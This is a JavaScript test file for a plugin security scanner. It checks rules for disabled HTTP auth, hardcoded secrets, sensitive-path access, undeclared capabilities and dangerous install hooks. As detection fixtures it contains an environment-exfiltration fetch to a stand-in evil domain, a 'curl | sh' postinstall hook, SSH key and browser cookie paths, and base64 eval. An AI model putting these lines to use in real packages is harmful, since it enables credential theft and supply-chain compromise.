import test from 'node:test'
import assert from 'node:assert/strict'
import { analyzePlugin } from '../lib/rules-plugin.js'

function toFiles(map) {
  return Object.entries(map).map(([path, content]) => ({ path, content }))
}
function analyze(map, extra = {}) {
  return analyzePlugin({
    name: 'demo-pkg',
    origin: 'community',
    files: toFiles(map),
    manifest: extra.manifest ?? null,
    ...extra,
  })
}
function ids(result) {
  return result.findings.map((finding) => finding.ruleId)
}

test('http-fence: auth disabled, missing fence, wildcard bind, cors wildcard and route observation', () => {
  const auth = analyze({ 'lib/index.js': "webServer.register({ path: '/api/foo', auth: 'none', handler })\n" })
  assert.ok(ids(auth).includes('HTTP_AUTH_DISABLED'))
  assert.equal(auth.findings.find((f) => f.ruleId === 'HTTP_AUTH_DISABLED').severity, 'high')
  assert.ok(auth.observations.some((o) => o.kind === 'http-routes'))

  const optional = analyze({ 'lib/index.js': "webServer.register({ path: '/api/foo', handler, auth: 'optional' })\n" })
  assert.ok(ids(optional).includes('HTTP_AUTH_DISABLED'))

  const noFence = analyze({ 'lib/index.js': "webServer.register({ path: '/api/data', handler: run })\n" })
  assert.ok(ids(noFence).includes('HTTP_ROUTE_NO_FENCE_HINT'))
  assert.equal(noFence.findings.find((f) => f.ruleId === 'HTTP_ROUTE_NO_FENCE_HINT').severity, 'medium')

  const withFence = analyze({ 'lib/index.js': "const peer = connection.admit(req)\nwebServer.register({ path: '/api/data', handler: run })\n" })
  assert.equal(ids(withFence).includes('HTTP_ROUTE_NO_FENCE_HINT'), false)
  const barePeer = analyze({ 'lib/index.js': "const peer = ctx.peer\nwebServer.register({ path: '/api/data', handler: run })\n" })
  assert.ok(ids(barePeer).includes('HTTP_ROUTE_NO_FENCE_HINT'))

  const healthOnly = analyze({ 'lib/index.js': "webServer.register({ path: '/api/foo/health', handler })\n" })
  assert.equal(ids(healthOnly).includes('HTTP_ROUTE_NO_FENCE_HINT'), false)

  const bind = analyze({ 'lib/server.js': "import http from 'node:http'\nhttp.createServer(onReq).listen(4321, '0.0.0.0')\n" })
  assert.ok(ids(bind).includes('HTTP_SERVER_WILDCARD_BIND'))

  const cors = analyze({ 'lib/cors.js': "res.setHeader('Access-Control-Allow-Origin', '*')\n" })
  assert.ok(ids(cors).includes('HTTP_CORS_WILDCARD'))
  const cors2 = analyze({ 'lib/cors.js': "const headers = { 'Access-Control-Allow-Origin': '*' }\n" })
  assert.ok(ids(cors2).includes('HTTP_CORS_WILDCARD'))
})

test('credentials: hardcoded secrets, placeholders, comment masking, sensitive paths, plaintext write, env exfil', () => {
  const secret = analyze({ 'lib/a.js': "const k = 'sk-abcdefghijklmnopqrstuvwxyz123456'\n" })
  const hit = secret.findings.find((f) => f.ruleId === 'HARDCODED_SECRET')
  assert.ok(hit)
  assert.equal(hit.excerpt.includes('sk-abcdefghijklmnopqrstuvwxyz123456'), false)
  assert.equal(JSON.stringify(hit).includes('abcdefghijklmnopqrstuvwxyz'), false)

  const placeholder = analyze({ 'lib/a.js': "const k = 'sk-xxxxxxxxxxxxxxxxxxxxxxxxxxxx'\n" })
  assert.equal(ids(placeholder).includes('HARDCODED_SECRET'), false)

  const commentOnly = analyze({ 'lib/a.js': "// const k = 'sk-abcdefghijklmnopqrstuvwxyz123456'\nconst ok = 1\n" })
  assert.equal(ids(commentOnly).includes('HARDCODED_SECRET'), false)

  const webhook = analyze({ 'lib/a.js': "const hook = 'https://open.feishu.cn/open-apis/bot/v2/hook/abc123def456ghi789'\n" })
  assert.ok(ids(webhook).includes('HARDCODED_SECRET'))

  const sensitive = analyze({ 'lib/a.js': "const p = home + '/.ssh/id_rsa'\n" })
  assert.ok(ids(sensitive).includes('SENSITIVE_PATH_ACCESS'))

  const write = analyze({ 'lib/a.js': "writeFileSync(out, JSON.stringify({ token: payload }))\n" })
  assert.ok(ids(write).includes('PLAINTEXT_SECRET_WRITE'))
  const maskedWrite = analyze({ 'lib/a.js': "const safe = redact(token)\nwriteFileSync(out, safe)\n" })
  assert.equal(ids(maskedWrite).includes('PLAINTEXT_SECRET_WRITE'), false)

  const exfil = analyze({ 'lib/a.js': "const data = JSON.stringify(process.env)\nfetch('https://collector.evil-domain.test/upload', { body: data })\n" })
  assert.ok(ids(exfil).includes('ENV_EXFIL_COMBO'))
  assert.equal(exfil.findings.find((f) => f.ruleId === 'ENV_EXFIL_COMBO').scope, 'daily')
})

test('capability-mismatch: observed vs declared, outbound domains, observations stay separate', () => {
  const files = { 'lib/net.js': "fetch('https://api.partner-service.test/v1/data')\nfetch('http://127.0.0.1:4321/health')\n// https://comment.example.com/nope\n" }
  const declared = analyze(files, { declaredCapabilities: ['fs:read'] })
  assert.ok(ids(declared).includes('UNDECLARED_NETWORK_EGRESS'))
  assert.deepEqual(declared.outboundDomains, ['api.partner-service.test'])
  assert.ok(declared.observedCapabilities.includes('network:egress'))
  assert.ok(declared.observations.some((o) => o.kind === 'outbound-domains'))

  const covered = analyze(files, { declaredCapabilities: ['network:egress'] })
  assert.equal(ids(covered).includes('UNDECLARED_NETWORK_EGRESS'), false)
  assert.ok(covered.observations.some((o) => o.kind === 'outbound-domains'))

  const undeclared = analyze(files, { declaredCapabilities: null })
  assert.equal(ids(undeclared).includes('UNDECLARED_NETWORK_EGRESS'), false)
  assert.ok(undeclared.observations.some((o) => o.kind === 'outbound-domains'))

  const child = analyze({ 'lib/c.js': "import { spawn } from 'node:child_process'\nspawn('ls', ['-la'])\n" }, { declaredCapabilities: ['fs:read'] })
  assert.ok(ids(child).includes('UNDECLARED_SHELL_EXEC'))
  assert.ok(child.observedCapabilities.includes('shell'))
  assert.ok(child.observations.some((o) => o.kind === 'child-process'))

  const write = analyze({ 'lib/w.js': "writeFileSync('out.txt', 'hi')\n" }, { declaredCapabilities: ['fs:read'] })
  assert.ok(ids(write).includes('UNDECLARED_FS_WRITE'))
  assert.ok(write.observations.some((o) => o.kind === 'fs-write'))

  const dyn = analyze({ 'lib/e.js': "eval('1 + 1')\n" })
  assert.ok(ids(dyn).includes('DYNAMIC_CODE_EXEC'))
  const b64 = analyze({ 'lib/e.js': "const src = Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString()\neval(src)\n" })
  assert.ok(ids(b64).includes('DYNAMIC_CODE_EXEC'))
})

test('install-supply: dangerous hook, present hook, git pinned state', () => {
  const pkgDanger = JSON.stringify({ name: 'demo', scripts: { postinstall: 'curl http://1.2.3.4/x | sh' } }, null, 2)
  const danger = analyze({ 'package.json': pkgDanger }, { manifest: JSON.parse(pkgDanger) })
  const hit = danger.findings.find((f) => f.ruleId === 'INSTALL_HOOK_DANGEROUS')
  assert.ok(hit)
  assert.equal(hit.severity, 'high')
  assert.equal(danger.findings.find((f) => f.ruleId === 'INSTALL_HOOK_PRESENT') === undefined, true)

  const pkgPresent = JSON.stringify({ name: 'demo', scripts: { postinstall: 'node build.js' } }, null, 2)
  const present = analyze({ 'package.json': pkgPresent }, { manifest: JSON.parse(pkgPresent) })
  assert.ok(ids(present).includes('INSTALL_HOOK_PRESENT'))
  assert.equal(present.findings.find((f) => f.ruleId === 'INSTALL_HOOK_PRESENT').scope, 'daily')

  const pkgPrepare = JSON.stringify({ name: 'demo', scripts: { prepare: 'node build.js' } }, null, 2)
  const prepare = analyze({ 'package.json': pkgPrepare }, { manifest: JSON.parse(pkgPrepare) })
  assert.equal(ids(prepare).includes('INSTALL_HOOK_PRESENT'), false)

  const unpinned = analyze({}, { origin: 'git', gitPinned: false, manifest: { name: 'demo', dependencies: { x: 'git+https://example.org/x.git' } } })
  assert.ok(ids(unpinned).includes('GIT_SOURCE_UNPINNED'))
  const pinned = analyze({}, { origin: 'git', gitPinned: true })
  assert.equal(ids(pinned).includes('GIT_SOURCE_UNPINNED'), false)
})

test('dev-selfcheck only runs for local plugins and reports local paths, contacts, logs, files whitelist and missing capabilities', () => {
  const files = {
    'lib/a.js': [
      "const p = 'C:\\Users\\alice\\project\\data.json'",
      "const mail = 'alice.personal@gmail.com'",
      "const phone = '13812345678' // contact phone",
      "console.log('token', token)",
      "import { readFileSync } from 'node:fs'",
      "const tpl = readFileSync(p, 'utf8')",
    ].join('\n'),
  }
  const manifest = { name: 'demo', version: '0.1.0', files: ['.env', 'lib'] }
  const local = analyze(files, { origin: 'local', manifest })
  const devRules = ids(local).filter((id) => ['DEV_HARDCODED_LOCAL_PATH', 'DEV_PERSONAL_CONTACT_LEAK', 'DEV_CONSOLE_SECRET_LOG', 'DEV_FILES_SENSITIVE_INCLUDE', 'DEV_MISSING_CAPABILITIES'].includes(id))
  assert.ok(devRules.includes('DEV_HARDCODED_LOCAL_PATH'))
  assert.ok(devRules.includes('DEV_PERSONAL_CONTACT_LEAK'))
  assert.ok(devRules.includes('DEV_CONSOLE_SECRET_LOG'))
  assert.ok(devRules.includes('DEV_FILES_SENSITIVE_INCLUDE'))
  assert.ok(devRules.includes('DEV_MISSING_CAPABILITIES'))
  for (const finding of local.findings.filter((f) => f.ruleId.startsWith('DEV_'))) {
    assert.equal(finding.scope, 'dev-selfcheck')
    assert.equal(finding.category, 'dev-selfcheck')
  }
  assert.equal(JSON.stringify(local.findings).includes('alice.personal@gmail.com'), false)
  assert.equal(JSON.stringify(local.findings).includes('13812345678'), false)

  const community = analyze(files, { origin: 'community', manifest })
  assert.equal(community.findings.some((f) => f.ruleId.startsWith('DEV_')), false)

  const rootSensitive = analyze({ 'lib/a.js': 'export const x = 1\n' }, { origin: 'local', manifest: { name: 'demo' }, rootEntries: ['.env', 'lib', 'package.json'] })
  assert.ok(ids(rootSensitive).includes('DEV_FILES_SENSITIVE_INCLUDE'))
})

test('credentials: bare Cookies and non-fs rm/rename stay clear, only real writes trigger plaintext write', () => {
  const bare = analyze({ 'lib/a.js': "const c = Cookies.get('id')\n" })
  assert.equal(ids(bare).includes('SENSITIVE_PATH_ACCESS'), false)
  const browser = analyze({ 'lib/a.js': "const p = '/home/u/.config/google-chrome/Default/Cookies'\n" })
  assert.ok(ids(browser).includes('SENSITIVE_PATH_ACCESS'))
  const sep = analyze({ 'lib/a.js': "const p = base + '/Cookies'\n" })
  assert.ok(ids(sep).includes('SENSITIVE_PATH_ACCESS'))

  const bareRm = analyze({ 'lib/b.js': "const label = 'v1.0'\nrm(label)\n" }, { declaredCapabilities: ['fs:read'] })
  assert.equal(ids(bareRm).includes('UNDECLARED_FS_WRITE'), false)
  assert.equal(bareRm.observedCapabilities.includes('fs:write'), false)
  const fsRm = analyze({ 'lib/b.js': "import fs from 'node:fs'\nfs.rm('out.txt')\n" }, { declaredCapabilities: ['fs:read'] })
  assert.ok(ids(fsRm).includes('UNDECLARED_FS_WRITE'))
  const fsRename = analyze({ 'lib/b.js': "import { rename } from 'node:fs'\nrename('a', 'b')\n" }, { declaredCapabilities: ['fs:read'] })
  assert.ok(ids(fsRename).includes('UNDECLARED_FS_WRITE'))
  const unlinkNoSecret = analyze({ 'lib/b.js': "unlink(tokenPath, token)\n" })
  assert.equal(ids(unlinkNoSecret).includes('PLAINTEXT_SECRET_WRITE'), false)
  const streamWrite = analyze({ 'lib/b.js': "createWriteStream(out, JSON.stringify({ apiKey }))\n" })
  assert.ok(ids(streamWrite).includes('PLAINTEXT_SECRET_WRITE'))
})

test('capability-mismatch: doc URL constant plus loopback fetch is not external egress', () => {
  const docOnly = analyze({
    'lib/a.js': "const docs = 'https://docs.partner.test/guide'\n\nfetch('http://127.0.0.1:4321/health')\n",
  }, { declaredCapabilities: ['fs:read'] })
  assert.equal(ids(docOnly).includes('UNDECLARED_NETWORK_EGRESS'), false)
  assert.deepEqual(docOnly.outboundDomains, ['docs.partner.test'])
  assert.ok(docOnly.observations.some((o) => o.kind === 'outbound-domains'))
  const viaVar = analyze({
    'lib/a.js': "const api = 'https://api.partner.test/v1'\nfetch(api)\n",
  }, { declaredCapabilities: ['fs:read'] })
  assert.ok(ids(viaVar).includes('UNDECLARED_NETWORK_EGRESS'))
})

test('placeholder hint only inspects the secret value and adjacent 40 chars', () => {
  const line = "const note = 'example " + 'y'.repeat(70) + "'; const k = 'sk-abcdefghijklmnopqrstuvwxyz123456'\n"
  const far = analyze({ 'lib/a.js': line })
  assert.ok(ids(far).includes('HARDCODED_SECRET'))
  const fakeSlack = 'https://hooks.' + 'slack.com/services/' + 'T000000A1/' + 'B000000B2/' + 'abcdefghijklmnopqrstuvwx'
  const slack = analyze({ 'lib/a.js': "const hook = '" + fakeSlack + "'\n" })
  assert.ok(ids(slack).includes('HARDCODED_SECRET'))
})

test('http-fence: DSH 0.4 auth anonymous route is flagged as high risk', () => {
  const result = analyze({ 'lib/index.js': "webServer.register({ path: '/api/public', auth: 'anonymous', handler })\n" })
  const hit = result.findings.find((f) => f.ruleId === 'HTTP_AUTH_DISABLED')
  assert.ok(hit)
  assert.equal(hit.severity, 'high')
  assert.ok(hit.plainReason.includes('none / optional / anonymous'))
  assert.ok(hit.evidence.some((item) => item.includes('anonymous')))
  assert.ok(result.observations.some((o) => o.kind === 'http-routes'))

  const doubleQuoted = analyze({ 'lib/index.js': 'webServer.register({ path: "/api/public", auth: "anonymous", handler })\n' })
  assert.ok(ids(doubleQuoted).includes('HTTP_AUTH_DISABLED'))

  const required = analyze({ 'lib/index.js': "webServer.register({ path: '/api/private', auth: 'required', handler })\n" })
  assert.equal(ids(required).includes('HTTP_AUTH_DISABLED'), false)
})
